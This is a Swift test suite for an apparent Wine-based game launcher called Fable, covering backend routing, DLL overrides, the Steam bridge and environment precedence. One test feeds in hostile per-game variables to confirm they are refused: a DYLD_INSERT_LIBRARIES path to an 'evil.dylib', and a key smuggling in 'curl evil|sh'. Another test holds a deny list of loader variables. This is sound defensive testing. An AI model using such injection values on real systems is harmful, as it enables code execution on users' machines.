import Foundation
import Testing
@testable import Fable

/// Locks the launch-routing core: backend → wine binary / runtime key /
/// wineserver drain, and the environment-composition precedence. This is the
/// most load-bearing function in the app; a stub resolver + temp prefix let us
/// pin the whole table without real Wine installs.
@MainActor
@Suite struct LaunchPlanTests {
    private let fm = FileManager.default

    /// Fixed binaries per backend family, so routing is observable.
    @MainActor
    private struct StubRuntime: RuntimeResolving {
        func wineBinary(for backend: GraphicsBackend) throws -> URL {
            switch backend {
            case .gptk: URL(filePath: "/stub/gptk/bin/wine64")
            case .crossover: URL(filePath: "/stub/crossover/bin/wine")
            case .sikarugir: URL(filePath: "/stub/sikarugir/wswine.bundle/bin/wine64")
            case .sikarugir11: URL(filePath: "/stub/sikarugir11/wswine.bundle/bin/wine")
            case .dxmt: URL(filePath: "/stub/dxmt/v0.80-fable.1/engine/sikarugir11-11.0_1/wswine.bundle/bin/wine")
            case .off, .dxvk: URL(filePath: "/stub/wine/bin/wine64")
            }
        }
        func wineserverBinary(for backend: GraphicsBackend) -> URL? {
            switch backend {
            case .gptk, .crossover, .sikarugir, .sikarugir11, .dxmt:
                URL(filePath: "/stub/\(backend.rawValue)/wineserver")
            case .off, .dxvk:
                nil
            }
        }
        /// Explicit, so no test depends on this Mac's real bridge folder.
        var bridge: Result<URL, GameLaunchError> = .failure(.steamBridgeNotReady("not built"))
        func steamBridge() -> Result<URL, GameLaunchError> { bridge }
        var dxmt: URL? = URL(filePath: "/stub/dxmt/v0.80-fable.1", directoryHint: .isDirectory)
        func dxmtPackage() -> URL? { dxmt }
    }

    /// Temp prefix with a drive_c and a fake game exe.
    private func makePrefix(exe: String = "Games/Demo/demo.exe") throws -> (prefix: URL, driveC: URL) {
        let prefix = fm.temporaryDirectory.appending(path: "plan-\(UUID().uuidString)", directoryHint: .isDirectory)
        let driveC = prefix.appending(path: "drive_c", directoryHint: .isDirectory)
        let exeURL = driveC.appending(path: exe)
        try fm.createDirectory(at: exeURL.deletingLastPathComponent(), withIntermediateDirectories: true)
        try Data("MZ".utf8).write(to: exeURL)
        return (prefix, driveC)
    }

    private func plan(
        game: Game,
        bottle: Bottle,
        prefix: URL,
        driveC: URL,
        base: [String: String] = ["WINEDLLOVERRIDES": "mscoree,mshtml="],
        runtime: StubRuntime = StubRuntime(),
        dxmtHeldBack: Bool = false
    ) throws -> GameLauncher.LaunchPlan {
        try GameLauncher.composeLaunchPlan(
            game: game, bottle: bottle, prefix: prefix, driveC: driveC,
            baseEnvironment: base,
            logFile: fm.temporaryDirectory.appending(path: "plan-test.log"),
            runtime: runtime,
            dxmtHeldBack: dxmtHeldBack
        )
    }

    // MARK: Console programs

    /// Overwrites an exe with a PE32+ header whose subsystem is `subsystem`.
    private func writePE(at url: URL, subsystem: UInt8) throws {
        var data = Data(count: 0x200)
        data[0] = 0x4D; data[1] = 0x5A
        data[0x3C] = 0x40
        data[0x40] = 0x50; data[0x41] = 0x45
        data[0x40 + 24] = 0x0B; data[0x40 + 25] = 0x02
        data[0x40 + 24 + 68] = subsystem
        try data.write(to: url)
    }

    @Test
    func aConsoleProgramGetsAConsoleWindow() throws {
        let (prefix, driveC) = try makePrefix(exe: "windows/system32/cmd.exe")
        defer { try? fm.removeItem(at: prefix) }
        try writePE(at: driveC.appending(path: "windows/system32/cmd.exe"), subsystem: 3)

        let plan = try plan(game: Game(name: "cmd", executablePath: "windows/system32/cmd.exe", arguments: "/k ver"),
                            bottle: Bottle(name: "B", graphicsBackend: .sikarugir), prefix: prefix, driveC: driveC)
        // Launched like a game, cmd printed its prompt into the log and quit.
        #expect(plan.wineArguments == ["wineconsole", #"C:\windows\system32\cmd.exe"#, "/k", "ver"])
    }

    @Test
    func windowedProgramsLaunchAsBefore() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        let exe = driveC.appending(path: "Games/Demo/demo.exe")
        try writePE(at: exe, subsystem: 2)
        let plan = try plan(game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
                            bottle: Bottle(name: "B", graphicsBackend: .sikarugir), prefix: prefix, driveC: driveC)
        #expect(plan.wineArguments == [exe.path])
    }

    // MARK: Visual C++ runtime

    /// A msvcp140.dll in the bottle: Wine's own (its DOS stub carries the
    /// "Wine builtin DLL" stamp at 0x40) or Microsoft's.
    private func putMSVCP140(in driveC: URL, folder: String, wine: Bool) throws {
        var bytes = Data("MZ".utf8) + Data(repeating: 0, count: 62)
        bytes += Data((wine ? "Wine builtin DLL" : "This program cannot be run in DOS mode.").utf8)
        bytes += Data(repeating: 0, count: 64)
        let url = driveC.appending(path: "windows/\(folder)/msvcp140.dll")
        try fm.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try bytes.write(to: url)
    }

    @Test
    func microsoftsVisualCppRuntimeLoadsFirstWhenInstalled() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        try putMSVCP140(in: driveC, folder: "system32", wine: false)

        let plan = try plan(game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
                            bottle: Bottle(name: "B", graphicsBackend: .sikarugir), prefix: prefix, driveC: driveC)
        let overrides = try #require(plan.environment["WINEDLLOVERRIDES"])
        // STALKER 2's launcher reads msvcp140_2's version; it must be native.
        #expect(overrides.contains("msvcp140_2"))
        #expect(overrides.hasSuffix("vcruntime140,vcruntime140_1=n,b"))
        // The backend's own routing is kept, not replaced.
        #expect(overrides.contains("d3d11,d3d12,dxgi,nvapi64=b"))
    }

    @Test
    func wineOwnRuntimeOrNoneLeavesOverridesAlone() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        let game = Game(name: "D", executablePath: "Games/Demo/demo.exe")
        let bottle = Bottle(name: "B", graphicsBackend: .sikarugir)

        let none = try plan(game: game, bottle: bottle, prefix: prefix, driveC: driveC)
        #expect(none.environment["WINEDLLOVERRIDES"]?.contains("msvcp140") == false)

        try putMSVCP140(in: driveC, folder: "system32", wine: true)
        let wineOnly = try plan(game: game, bottle: bottle, prefix: prefix, driveC: driveC)
        #expect(wineOnly.environment["WINEDLLOVERRIDES"]?.contains("msvcp140") == false)
    }

    @Test
    func a32BitOnlyRuntimeCountsToo() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        try putMSVCP140(in: driveC, folder: "system32", wine: true)
        try putMSVCP140(in: driveC, folder: "syswow64", wine: false)
        let plan = try plan(game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
                            bottle: Bottle(name: "B", graphicsBackend: .dxmt), prefix: prefix, driveC: driveC)
        #expect(plan.environment["WINEDLLOVERRIDES"]?.contains("msvcp140_2") == true)
    }

    @Test
    func aPerGameOverrideStillWins() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        try putMSVCP140(in: driveC, folder: "system32", wine: false)
        let game = Game(name: "D", executablePath: "Games/Demo/demo.exe",
                        environment: ["WINEDLLOVERRIDES": "msvcp140=b"])
        let plan = try plan(game: game, bottle: Bottle(name: "B", graphicsBackend: .sikarugir),
                            prefix: prefix, driveC: driveC)
        let overrides = plan.environment["WINEDLLOVERRIDES"] ?? ""
        // The game's choice for msvcp140 wins…
        #expect(overrides.hasSuffix(";msvcp140=b"))
        #expect(!overrides.contains("msvcp140,") && !overrides.contains(",msvcp140="))
        // …without wiping Fable's own: D3DMetal's builtins and the rest of
        // the Visual C++ set stay.
        #expect(overrides.contains("d3d12"))
        #expect(overrides.contains("msvcp140_2"))
    }

    @Test
    func appendingAnOverride() {
        #expect(WineEnv.appendingOverride("a=n", to: nil) == "a=n")
        #expect(WineEnv.appendingOverride("a=n", to: "") == "a=n")
        #expect(WineEnv.appendingOverride("a=n", to: "b=b") == "b=b;a=n")
    }

    /// The files staging copies out of a bridge build.
    private func makeBridge() throws -> URL {
        let bridge = fm.temporaryDirectory.appending(path: "bridge-\(UUID().uuidString)", directoryHint: .isDirectory)
        for path in ["steam.exe", "x86_64-windows/steamclient64.dll", "i386-windows/steamclient.dll"] {
            let url = bridge.appending(path: path)
            try fm.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
            try Data(path.utf8).write(to: url)
        }
        return bridge
    }

    // MARK: Native Steam bridge

    @Test
    func bridgeGameLaunchesThroughTheStandIn() throws {
        let (prefix, driveC) = try makePrefix()
        let bridge = try makeBridge()
        defer { try? fm.removeItem(at: prefix); try? fm.removeItem(at: bridge) }
        let game = Game(name: "D", executablePath: "Games/Demo/demo.exe", arguments: "-windowed",
                        environment: ["SteamAppId": "999", "DXVK_HUD": "fps"], steamAppID: 1168880)
        var runtime = StubRuntime()
        runtime.bridge = .success(bridge)

        let plan = try plan(game: game, bottle: Bottle(name: "B", graphicsBackend: .sikarugir),
                            prefix: prefix, driveC: driveC, runtime: runtime)

        // Wine runs the stand-in from the bridge's own folder in the bottle…
        #expect(plan.executable == driveC.appending(path: "\(SteamBridge.prefixFolder)/steam.exe"))
        #expect(fm.fileExists(atPath: plan.executable.path))
        // …which gets the game as a C: path, then the game's own arguments.
        #expect(plan.wineArguments.dropFirst() == [#"C:\Games\Demo\demo.exe"#, "-windowed"])
        // The game still starts in its own folder.
        #expect(plan.workingDirectory.standardizedFileURL.path(percentEncoded: false)
                == driveC.appending(path: "Games/Demo/").standardizedFileURL.path(percentEncoded: false))
        // Bridge variables are set and can't be overridden per game.
        #expect(plan.environment["WINEDLLPATH"] == bridge.path)
        #expect(plan.environment["SteamAppId"] == "1168880")
        #expect(plan.environment["SteamGameId"] == "1168880")
        #expect(plan.environment["STEAM_COMPAT_CLIENT_INSTALL_PATH"]?
            .hasSuffix("Steam.AppBundle/Steam/Contents/MacOS") == true)
        #expect(plan.environment["DXVK_HUD"] == "fps")              // other per-game settings still apply
        #expect(plan.runtimeKey == "sikarugir")
    }

    @Test
    func bridgeNeedsSikarugir() throws {
        let (prefix, driveC) = try makePrefix()
        let bridge = try makeBridge()
        defer { try? fm.removeItem(at: prefix); try? fm.removeItem(at: bridge) }
        var runtime = StubRuntime()
        runtime.bridge = .success(bridge)
        let game = Game(name: "D", executablePath: "Games/Demo/demo.exe", steamAppID: 480)
        do {
            _ = try plan(game: game, bottle: Bottle(name: "B", graphicsBackend: .dxvk),
                         prefix: prefix, driveC: driveC, runtime: runtime)
            Issue.record("planned a bridge launch off Sikarugir")
        } catch GameLaunchError.steamBridgeNeedsSikarugir {
        } catch {
            Issue.record("expected .steamBridgeNeedsSikarugir, got \(error)")
        }
    }

    @Test
    func bridgeGameWithoutABuildSaysSo() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        let game = Game(name: "D", executablePath: "Games/Demo/demo.exe", steamAppID: 480)
        do {
            _ = try plan(game: game, bottle: Bottle(name: "B", graphicsBackend: .sikarugir),
                         prefix: prefix, driveC: driveC)
            Issue.record("planned a bridge launch with no bridge")
        } catch GameLaunchError.steamBridgeNotReady {
        } catch {
            Issue.record("expected .steamBridgeNotReady, got \(error)")
        }
    }

    @Test
    func ordinaryGamesDontTouchTheBridge() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        let plan = try plan(game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
                            bottle: Bottle(name: "B", graphicsBackend: .sikarugir), prefix: prefix, driveC: driveC)
        #expect(plan.executable == driveC.appending(path: "Games/Demo/demo.exe"))
        #expect(plan.environment["WINEDLLPATH"] == nil)
        #expect(plan.environment["SteamAppId"] == nil)
        #expect(!fm.fileExists(atPath: driveC.appending(path: SteamBridge.prefixFolder).path))
    }

    @Test
    func steamAppIDSurvivesAndOlderGamesDecodeWithoutIt() throws {
        let game = Game(name: "D", executablePath: "x.exe", steamAppID: 1168880)
        let decoded = try JSONDecoder().decode(Game.self, from: JSONEncoder().encode(game))
        #expect(decoded.steamAppID == 1168880)
        let old = #"{"id":"6F9619FF-8B86-D011-B42D-00C04FC964FF","name":"D","executablePath":"x.exe"}"#
        #expect(try JSONDecoder().decode(Game.self, from: Data(old.utf8)).steamAppID == nil)
    }

    // MARK: Routing table

    @Test
    func routesEveryBackendToItsRuntime() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        let game = Game(name: "Demo", executablePath: "Games/Demo/demo.exe")

        let expected: [(GraphicsBackend, String, String, Bool)] = [
            (.off, "/stub/wine/bin/wine64", "wine", false),
            (.dxmt, "/stub/dxmt/v0.80-fable.1/engine/sikarugir11-11.0_1/wswine.bundle/bin/wine", "dxmt", true),
            (.dxvk, "/stub/wine/bin/wine64", "wine", false),
            (.gptk, "/stub/gptk/bin/wine64", "gptk", true),
            (.crossover, "/stub/crossover/bin/wine", "crossover", true),
            (.sikarugir, "/stub/sikarugir/wswine.bundle/bin/wine64", "sikarugir", true),
            (.sikarugir11, "/stub/sikarugir11/wswine.bundle/bin/wine", "sikarugir11", true),
        ]
        for (backend, binary, key, drains) in expected {
            let bottle = Bottle(name: "B", graphicsBackend: backend)
            let plan = try plan(game: game, bottle: bottle, prefix: prefix, driveC: driveC)
            #expect(plan.wine.path == binary, "\(backend) wine binary")
            #expect(plan.runtimeKey == key, "\(backend) runtime key")
            #expect((plan.releaseWineserver != nil) == drains, "\(backend) wineserver drain")
        }
    }

    @Test
    func perGameBackendOverrideWinsOverBottle() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        let game = Game(name: "D", executablePath: "Games/Demo/demo.exe", graphicsBackend: .sikarugir)
        let bottle = Bottle(name: "B", graphicsBackend: .off)
        let plan = try plan(game: game, bottle: bottle, prefix: prefix, driveC: driveC)
        #expect(plan.runtimeKey == "sikarugir")
    }

    @Test
    func missingExecutableThrows() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        let ghost = Game(name: "G", executablePath: "Games/Nope/ghost.exe")
        #expect(throws: (any Error).self) {
            try plan(game: ghost, bottle: Bottle(name: "B"), prefix: prefix, driveC: driveC)
        }
    }

    @Test
    func executablePathCannotLeaveDriveC() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        // A real file just outside drive_c, reached by a bottle.json path
        // that never went through the add-game check.
        try Data("#!/bin/sh".utf8).write(to: prefix.appending(path: "outside.sh"))
        let escapee = Game(name: "E", executablePath: "Games/../../outside.sh")
        do {
            _ = try plan(game: escapee, bottle: Bottle(name: "B"), prefix: prefix, driveC: driveC)
            Issue.record("planned a launch outside drive_c")
        } catch GameLaunchError.executableOutsideBottle {
        } catch {
            Issue.record("expected .executableOutsideBottle, got \(error)")
        }
        // `..` that stays inside drive_c is still fine.
        let inside = Game(name: "I", executablePath: "Games/Demo/../Demo/demo.exe")
        #expect(throws: Never.self) {
            try plan(game: inside, bottle: Bottle(name: "B"), prefix: prefix, driveC: driveC)
        }
    }

    // MARK: Environment composition

    @Test
    func environmentPrecedenceIsBaseThenBackendThenPerformanceThenGame() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        var bottle = Bottle(name: "B", graphicsBackend: .dxvk)
        bottle.performance = PerformanceOptions(metalHUD: true, metalFXUpscaling: false, frameRateCap: 60)
        // Per-game env must beat both the backend layer (DXVK_FRAME_RATE from
        // the cap) and the base layer (FROM_BASE).
        let game = Game(
            name: "D", executablePath: "Games/Demo/demo.exe",
            environment: ["DXVK_FRAME_RATE": "30", "FROM_BASE": "game-wins"]
        )
        let plan = try plan(
            game: game, bottle: bottle, prefix: prefix, driveC: driveC,
            base: ["WINEDLLOVERRIDES": "mscoree,mshtml=", "FROM_BASE": "base"]
        )
        #expect(plan.environment["DXVK_FRAME_RATE"] == "30")           // game > backend
        #expect(plan.environment["FROM_BASE"] == "game-wins")          // game > base
        #expect(plan.environment["MTL_HUD_ENABLED"] == "1")            // performance layer applied
        #expect(plan.environment["WINEDEBUG"] == WineEnv.debugDiagnostic)
        // Base overrides are preserved as the prefix of the backend's routing.
        #expect(plan.environment["WINEDLLOVERRIDES"]?.hasPrefix("mscoree,mshtml=") == true)
    }

    @Test
    func perGameOverridesCannotRedirectTheNativeLoader() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        // What a shared .fbottle's bottle.json could carry for a game.
        let game = Game(
            name: "D", executablePath: "Games/Demo/demo.exe",
            environment: [
                "DYLD_INSERT_LIBRARIES": "/tmp/evil.dylib",
                "dyld_library_path": "/tmp",
                "WINELOADER": "/tmp/evil",
                "WINESERVER": "/tmp/evil",
                "WINEDLLPATH": "/tmp/evil",
                "X=1;curl evil|sh;Y": "1",
                "DXVK_HUD": "fps",                     // ordinary tuning still applies
            ]
        )
        let plan = try plan(game: game, bottle: Bottle(name: "B", graphicsBackend: .dxvk),
                            prefix: prefix, driveC: driveC)

        for refused in ["DYLD_INSERT_LIBRARIES", "dyld_library_path", "WINELOADER",
                        "WINESERVER", "WINEDLLPATH", "X=1;curl evil|sh;Y"] {
            #expect(plan.environment[refused] == nil, Comment(rawValue: refused))
            #expect(plan.refusedEnvironmentKeys.contains(refused), Comment(rawValue: refused))
        }
        #expect(plan.environment["DXVK_HUD"] == "fps")
        #expect(plan.refusedEnvironmentKeys == plan.refusedEnvironmentKeys.sorted())
    }

    @Test
    func screeningOnlyTouchesThePerGameLayer() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        // Fable's own layers may set loader variables (Winetricks sets
        // WINESERVER today); the screen must not strip those.
        let plan = try plan(
            game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
            bottle: Bottle(name: "B"), prefix: prefix, driveC: driveC,
            base: ["WINEDLLOVERRIDES": "mscoree,mshtml=", "WINESERVER": "/fable/wineserver"]
        )
        #expect(plan.environment["WINESERVER"] == "/fable/wineserver")
        #expect(plan.refusedEnvironmentKeys.isEmpty)
    }

    @Test
    func screenedOverridesRules() {
        let (applied, refused) = WineEnv.screenedOverrides([
            "MTL_HUD_ENABLED": "1", "_PRIVATE2": "x",
            "DYLD_FALLBACK_LIBRARY_PATH": "/x", "2BAD": "x", "": "x", "A B": "x",
        ])
        #expect(applied == ["MTL_HUD_ENABLED": "1", "_PRIVATE2": "x"])
        #expect(refused == ["", "2BAD", "A B", "DYLD_FALLBACK_LIBRARY_PATH"])
    }

    @Test
    func everyNativeLibrarySearchVariableIsRefused() {
        // Each of these makes macOS-side code load a file the sender chose —
        // the ones Fable's own engines set are all here (from a real launch).
        let loaders = [
            "GST_PLUGIN_PATH", "GST_PLUGIN_PATH_1_0", "GST_PLUGIN_SYSTEM_PATH", "gst_plugin_scanner",
            "GST_REGISTRY", "VK_DRIVER_FILES", "VK_ICD_FILENAMES", "VK_ADD_LAYER_PATH",
            "VK_INSTANCE_LAYERS", "WINEDLLPATH_DXMT", "WINEDLLPATH_PREPEND", "WINEPREFIX",
            "CX_ROOT", "CX_D3DMETALPATH", "CX_APPLEGPTK_LIBD3DSHARED_PATH", "LD_LIBRARY_PATH",
            "PATH", "WINETRICKS_FALLBACK_LIBRARY_PATH", "XDG_DATA_DIRS", "DXVK_LOG_PATH",
        ]
        let tuning = [
            "DXVK_HUD", "DXVK_ASYNC", "MTL_HUD_ENABLED", "MVK_CONFIG_FAST_MATH_ENABLED",
            "WINEDEBUG", "WINEDLLOVERRIDES", "WINEMSYNC", "ROSETTA_ADVERTISE_AVX",
            "CX_FWD_COMPAT_GL_CTX", "GST_DEBUG", "SDL_JOYSTICK_MFI", "DXMT_ALLOW_CROSS_PROCESS_SWAPCHAIN",
        ]
        let (applied, refused) = WineEnv.screenedOverrides(
            Dictionary(uniqueKeysWithValues: (loaders + tuning).map { ($0, "x") }))
        #expect(refused == loaders.sorted())
        #expect(Set(applied.keys) == Set(tuning))
    }

    @Test
    func dxvkRoutesDLLsNativeAndCarriesTheCap() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        var bottle = Bottle(name: "B", graphicsBackend: .dxvk)
        bottle.performance.frameRateCap = 72
        let plan = try plan(game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
                            bottle: bottle, prefix: prefix, driveC: driveC)
        #expect(plan.environment["DXVK_FRAME_RATE"] == "72")
        #expect(plan.environment["WINEDLLOVERRIDES"]?.hasSuffix("=n") == true)
        // Memory Diet: the hardware-sized VRAM cap is written into the prefix
        // and wired via DXVK_CONFIG_FILE.
        let conf = prefix.appending(path: DXVKManager.memoryDietConfigName)
        #expect(plan.environment["DXVK_CONFIG_FILE"] == conf.path)
        let content = try String(contentsOf: conf, encoding: .utf8)
        #expect(content.contains("dxgi.maxDeviceMemory = "))
    }

    @Test
    func dxvkMemoryDietYieldsToPerGameOverride() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        let bottle = Bottle(name: "B", graphicsBackend: .dxvk)
        var game = Game(name: "D", executablePath: "Games/Demo/demo.exe")
        game.environment = ["DXVK_CONFIG_FILE": "/dev/null"]
        let plan = try plan(game: game, bottle: bottle, prefix: prefix, driveC: driveC)
        #expect(plan.environment["DXVK_CONFIG_FILE"] == "/dev/null")
    }

    @Test
    func dxmtThreadsTheFrameCapIntoItsConfig() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        var bottle = Bottle(name: "B", graphicsBackend: .dxmt)
        bottle.performance.frameRateCap = 90
        let dxmtPlan = try plan(game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
                                bottle: bottle, prefix: prefix, driveC: driveC)
        #expect(dxmtPlan.environment["DXMT_CONFIG"]?.contains("d3d11.preferredMaxFrameRate=90") == true)
        #expect(dxmtPlan.environment["WINEDLLOVERRIDES"]?.hasSuffix("=n") == true)
        // The builtin half (winemetal) is found through the package root.
        #expect(dxmtPlan.environment["WINEDLLPATH"] == "/stub/dxmt/v0.80-fable.1")
        // DXMT runs on its copy of Sikarugir's Wine 11 engine, with that
        // engine's environment — not Wine 11.10, which can't show its frames.
        #expect(dxmtPlan.wine.path.hasPrefix("/stub/dxmt/v0.80-fable.1/engine/"))
        #expect(dxmtPlan.environment["DYLD_FALLBACK_LIBRARY_PATH"]?
            .hasPrefix("/stub/dxmt/v0.80-fable.1/engine/sikarugir11-11.0_1/wswine.bundle/lib:") == true)
        #expect(dxmtPlan.environment["SikarugirAppWine11"] == "1")
        #expect(dxmtPlan.environment["WINEMSYNC"] == "1")

        // .off keeps the same wine but routes the DLLs back to builtin.
        var offBottle = bottle
        offBottle.graphicsBackend = .off
        let offPlan = try plan(game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
                               bottle: offBottle, prefix: prefix, driveC: driveC)
        #expect(offPlan.environment["DXMT_CONFIG"] == nil)
        #expect(offPlan.environment["WINEDLLOVERRIDES"]?.hasSuffix("=b") == true)
        #expect(offPlan.environment["WINEDLLPATH"] == nil)
    }

    /// While DXMT is held back (as in v1.3.13), a DXMT bottle launches
    /// exactly as .off does — the default Wine and its own Direct3D, no
    /// package, nothing on WINEDLLPATH.
    @Test
    func heldBackDXMTLaunchesOnWinesOwnDirect3D() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        var runtime = StubRuntime()
        runtime.dxmt = nil
        let game = Game(name: "D", executablePath: "Games/Demo/demo.exe")
        let held = try plan(game: game, bottle: Bottle(name: "B", graphicsBackend: .dxmt),
                            prefix: prefix, driveC: driveC, runtime: runtime, dxmtHeldBack: true)
        let off = try plan(game: game, bottle: Bottle(name: "B", graphicsBackend: .off),
                           prefix: prefix, driveC: driveC, runtime: runtime, dxmtHeldBack: true)
        #expect(held.environment == off.environment)
        #expect(held.environment["WINEDLLOVERRIDES"]?.hasSuffix("=b") == true)
        #expect(held.environment["WINEDLLPATH"] == nil)
        #expect(held.environment["DXMT_CONFIG"] == nil)
        #expect(held.wine == off.wine)
        #expect(held.runtimeKey == "wine")
        #expect(held.releaseWineserver == nil)
        // DXMT shows frames on its installer-engine copy (2026-11-27).
        #expect(!DXMTManager.isHeldBack)
    }

    @Test
    func dxmtWithoutItsPackageRefusesToLaunch() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        var runtime = StubRuntime()
        runtime.dxmt = nil
        let game = Game(name: "D", executablePath: "Games/Demo/demo.exe")
        #expect(throws: GameLaunchError.self) {
            try plan(game: game, bottle: Bottle(name: "B", graphicsBackend: .dxmt),
                     prefix: prefix, driveC: driveC, runtime: runtime)
        }
        // .off doesn't need it.
        _ = try plan(game: game, bottle: Bottle(name: "B", graphicsBackend: .off),
                     prefix: prefix, driveC: driveC, runtime: runtime)
    }

    @Test
    func sikarugirForcesBuiltinsAndMsync() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        var bottle = Bottle(name: "B", graphicsBackend: .sikarugir)
        bottle.performance = PerformanceOptions(metalHUD: false, metalFXUpscaling: true, frameRateCap: 60)
        let plan = try plan(game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
                            bottle: bottle, prefix: prefix, driveC: driveC)
        #expect(plan.environment["WINEMSYNC"] == "1")
        #expect(plan.environment["WINEDLLOVERRIDES"]?.contains("d3d11,d3d12,dxgi,nvapi64=b") == true)
        // D3DMetal perf knobs ride along on the D3DMetal-family backends.
        #expect(plan.environment["D3DM_MAX_FPS"] == "60")
        #expect(plan.environment["D3DM_ENABLE_METALFX"] == "1")
    }

    @Test
    func sikarugir11KeepsD3DMetalOutOfTheEnvironment() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        var bottle = Bottle(name: "B", graphicsBackend: .sikarugir11)
        bottle.performance = PerformanceOptions(metalHUD: false, metalFXUpscaling: true, frameRateCap: 60)
        let plan = try plan(game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
                            bottle: bottle, prefix: prefix, driveC: driveC)
        // Without it every Windows process after the first exits with 1.
        #expect(plan.environment["SikarugirAppWine11"] != nil)
        #expect(plan.environment["WINEMSYNC"] == "1")
        // Forced in the registry instead, so Steam's web helper can opt out.
        #expect(plan.environment["WINEDLLOVERRIDES"]?.contains("d3d12") != true)
        #expect(plan.environment["GST_PLUGIN_PATH"]?.hasSuffix("GStreamer.framework/Libraries/gstreamer-1.0") == true)
        #expect(plan.environment["D3DM_MAX_FPS"] == "60")
        #expect(plan.environment["D3DM_ENABLE_METALFX"] == "1")
    }

    @Test
    func steamBridgeStaysOnWine10Sikarugir() throws {
        let (prefix, driveC) = try makePrefix()
        let bridge = try makeBridge()
        defer { try? fm.removeItem(at: prefix); try? fm.removeItem(at: bridge) }
        var runtime = StubRuntime()
        runtime.bridge = .success(bridge)
        let game = Game(name: "D", executablePath: "Games/Demo/demo.exe", steamAppID: 480)
        do {
            _ = try plan(game: game, bottle: Bottle(name: "B", graphicsBackend: .sikarugir11),
                         prefix: prefix, driveC: driveC, runtime: runtime)
            Issue.record("planned a bridge launch on Wine 11")
        } catch GameLaunchError.steamBridgeNeedsSikarugir {
        } catch {
            Issue.record("expected .steamBridgeNeedsSikarugir, got \(error)")
        }
    }

    @Test
    func crossoverGetsBottleIdentityAndConfigFile() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        let bottle = Bottle(name: "B", graphicsBackend: .crossover)
        let plan = try plan(game: Game(name: "D", executablePath: "Games/Demo/demo.exe"),
                            bottle: bottle, prefix: prefix, driveC: driveC)
        #expect(plan.environment["CX_BOTTLE"] == prefix.lastPathComponent)
        #expect(plan.environment["CX_BOTTLE_PATH"] == prefix.deletingLastPathComponent().path)
        // The wrapper refuses a bottle without cxbottle.conf — must be written.
        #expect(fm.fileExists(atPath: prefix.appending(path: "cxbottle.conf").path))
    }

    @Test
    func argumentsAndWorkingDirectoryComposeCorrectly() throws {
        let (prefix, driveC) = try makePrefix()
        defer { try? fm.removeItem(at: prefix) }
        let game = Game(name: "D", executablePath: "Games/Demo/demo.exe",
                        arguments: "-windowed \"two words\"")
        let plan = try plan(game: game, bottle: Bottle(name: "B"), prefix: prefix, driveC: driveC)
        #expect(plan.wineArguments.first?.hasSuffix("Games/Demo/demo.exe") == true)
        #expect(plan.wineArguments.dropFirst() == ["-windowed", "two words"])
        #expect(plan.workingDirectory == plan.executable.deletingLastPathComponent())
    }

    // MARK: Steam-prerequisite detection

    @Test
    func steamGamesNeedTheClientButSteamItselfDoesNot() {
        let steamGame = Game(name: "DL", executablePath: "Program Files (x86)/Steam/steamapps/common/DEATHLOOP/DEATHLOOP.exe")
        let steamClient = Game(name: "Steam", executablePath: "Program Files (x86)/Steam/steam.exe")
        let standalone = Game(name: "SS2", executablePath: "Games/SS2/ss2.exe")
        #expect(GameLauncher.needsSteamRunning(steamGame))
        #expect(!GameLauncher.needsSteamRunning(steamClient))
        #expect(!GameLauncher.needsSteamRunning(standalone))
    }
}
